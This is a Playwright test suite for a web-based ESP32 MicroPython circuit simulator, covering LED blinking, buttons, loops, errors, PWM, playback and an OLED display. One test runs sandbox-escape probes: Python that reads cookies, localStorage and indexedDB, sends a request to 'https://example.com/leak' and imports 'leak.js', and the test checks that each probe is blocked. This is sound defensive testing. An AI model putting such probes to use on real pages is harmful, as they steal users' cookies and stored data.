import { expect, test, type Page } from "@playwright/test";

const state = (page: Page) => page.getByTestId("code-state");
const output = (page: Page) => page.getByRole("log", { name: "Output" });
const clock = (page: Page) => page.getByTestId("run-clock");
/** Simulated seconds, from "t = 1.25 s" or "t = 250 ms". */
const seconds = async (page: Page) => {
  const [, n, u] = /t = ([\d.]+) ([mµ]?)s/.exec((await clock(page).textContent())!) ?? [];
  return Number(n) * (u === "m" ? 1e-3 : u ? 1e-6 : 1);
};

/** Open an example with a board, and its code by a double-click on the board. */
async function open(page: Page, id: string, edit = false) {
  await page.goto(`/app?example=${id}`);
  const board = page.locator('g.part[data-part="esp32"]');
  await expect(board).toBeVisible();
  if (edit) await page.getByRole("button", { name: "Duplicate to edit" }).first().click();
  await expect(async () => {
    const b = (await board.boundingBox())!;
    await page.mouse.dblclick(b.x + b.width / 2, b.y + b.height / 2);
    await expect(page.getByRole("tab", { name: "Code" })).toHaveAttribute("aria-selected", "true", { timeout: 1000 });
  }).toPass();
  await expect(page.getByLabel("Code", { exact: true })).toBeVisible();
}

async function write(page: Page, code: string) {
  await page.getByLabel("Code", { exact: true }).click();
  await page.keyboard.press("ControlOrMeta+a");
  await page.keyboard.press("Delete");
  // as one insertion: typing would indent and complete by itself
  await page.keyboard.insertText(code);
}
const run = (page: Page) => page.getByRole("button", { name: "Run code" }).click();

test("a program blinks an LED in real time, and Stop ends it", async ({ page }) => {
  const errors: string[] = [];
  page.on("pageerror", (e) => errors.push(e.message));
  await open(page, "esp32-blink");
  await run(page);
  await expect(state(page)).toHaveText("Running");
  const glow = page.locator('g.part[data-part="led"] .led-glow');
  await expect(glow).toHaveCount(1);
  await expect(glow).toHaveCount(0);
  await expect(glow).toHaveCount(1);
  const [t0, w0] = [await seconds(page), Date.now()];
  await page.waitForTimeout(2000);
  const speed = ((await seconds(page)) - t0) / ((Date.now() - w0) / 1000);
  expect(speed).toBeGreaterThan(0.8);
  expect(speed).toBeLessThan(1.2);

  await page.getByRole("button", { name: "Stop", exact: true }).click();
  await expect(state(page)).toHaveText("Not running");
  // the circuit goes on without it
  const t = await clock(page).textContent();
  await expect(clock(page)).not.toHaveText(t!);
  expect(errors).toEqual([]);
});

test("a button pressed on the schematic reaches the program", async ({ page }) => {
  await open(page, "esp32-button");
  await run(page);
  await expect(state(page)).toHaveText("Running");
  await expect(clock(page)).toContainText("t =");
  const glow = page.locator('g.part[data-part="led"] .led-glow');
  const press = page.locator(".act-row", { hasText: "SW1" });
  const box = (await press.boundingBox())!;
  await page.mouse.move(box.x + 20, box.y + 10);
  for (const [lit, says] of [[1, "on"], [0, "off"]] as const) {
    await page.mouse.down();
    await expect(output(page).locator("div").last()).toHaveText(says);
    await expect(glow).toHaveCount(lit);
    await page.mouse.up();
    await page.waitForTimeout(300);
  }
});

test("an endless loop leaves the page alone, and can be stopped and run again", async ({ page }) => {
  await open(page, "esp32-blink", true);
  await write(page, "print('start')\nwhile True: pass\n");
  await run(page);
  await expect(output(page)).toHaveText("start");
  await expect(state(page)).toHaveText("Running without a pause");
  await page.getByRole("button", { name: "Stop", exact: true }).click();
  await expect(state(page)).toHaveText("Not running");
  // the simulation was never lost: it goes on from where it was
  const t = await clock(page).textContent();
  await expect(clock(page)).not.toHaveText(t!);

  await write(page, "from machine import Pin\nled = Pin(2, Pin.OUT)\nled.on()\nprint('done')\n");
  await run(page);
  await expect(state(page)).toHaveText("Finished");
  await expect(output(page)).toContainText("done");
  await expect(page.locator('g.part[data-part="led"] .led-glow')).toHaveCount(1);
});

test("an error shows its line, and the code is kept with the circuit", async ({ page }) => {
  await open(page, "esp32-blink", true);
  await write(page, "import time\ntime.sleep(0.1)\nprint(1 / 0)\n");
  await run(page);
  await expect(state(page)).toHaveText("Stopped by an error");
  await expect(output(page)).toContainText('File "main.py", line 3');
  await expect(output(page)).toContainText("ZeroDivisionError");
  await expect(page.locator(".cm-error-line")).toHaveText("print(1 / 0)");
  await page.reload();
  await page.getByRole("tab", { name: "Code" }).click();
  await expect(page.locator(".cm-content")).toContainText("print(1 / 0)");
  // it didn't start by itself
  await expect(state(page)).toHaveText("Not running");
});

test("a program can't reach the site, its storage or the network", async ({ page }) => {
  const asked: string[] = [];
  await open(page, "esp32-blink", true);
  await write(
    page,
    [
      "import js",
      "def t(name, f):",
      "    try: print(name, 'got', f())",
      "    except BaseException as e: print(name, 'blocked', type(e).__name__)",
      "t('storage', lambda: js.localStorage.length)",
      "t('cookie', lambda: js.document.cookie)",
      "t('db', lambda: js.indexedDB.open('x'))",
      "t('xhr', lambda: (lambda x: (x.open('GET', 'https://example.com/leak', False), x.send(), x.status))(js.XMLHttpRequest.new()))",
      "t('site', lambda: (lambda x: (x.open('GET', js.location.origin + '/api/config', False), x.send(), x.status))(js.XMLHttpRequest.new()))",
      "t('import', lambda: js.importScripts('https://example.com/leak.js'))",
      "print('origin', js.location.origin)",
      "print('end')",
    ].join("\n"),
  );
  page.on("request", (r) => asked.push(r.url()));
  await run(page);
  await expect(state(page)).toHaveText(/Finished|Stopped by an error/);
  const said = await output(page).innerText();
  expect(said).not.toContain("got");
  expect(asked.filter((u) => /example\.com|\/api\/config/.test(u))).toEqual([]);
});

test("PWM drives a fan whose speed follows the knob, at real time", async ({ page }) => {
  await open(page, "esp32-fan", true);
  await run(page);
  await expect(output(page)).toContainText("fan: 49 %");
  const slider = page.locator(".act-row", { hasText: "RV1" }).locator("input");
  await slider.fill("90");
  await expect(output(page)).toContainText(/fan: (89|90) %/);
  await expect(page.locator(".run-slow")).toHaveCount(0);
});

test("a program is recorded, plotted and played back", async ({ page }) => {
  await open(page, "esp32-blink");
  await page.getByRole("button", { name: /^Record / }).click();
  await expect(page.getByRole("tab", { name: "Results" })).toHaveAttribute("aria-selected", "true", { timeout: 20_000 });
  await expect(page.locator(".bottom .pill").first()).toHaveText("Done");
  await page.getByRole("button", { name: "Play back on the schematic" }).click();
  const glow = page.locator('g.part[data-part="led"] .led-glow');
  // it goes on and off again as the time shown moves on
  await expect(glow).toHaveCount(1);
  await expect(glow).toHaveCount(0);
  await expect(glow).toHaveCount(1);
});

test("the thermometer draws the sensor's temperature on the display", async ({ page }) => {
  await open(page, "esp32-thermometer", true);
  await run(page);
  await expect(output(page)).toHaveText("found: ['0x3c', '0x48']");
  const picture = page.getByTestId("oled");
  await expect(picture).toHaveAttribute("d", /M/);
  const warm = await picture.getAttribute("d");
  await page.getByRole("slider", { name: "U3 temperature" }).fill("45");
  await expect(picture).not.toHaveAttribute("d", warm!);
});
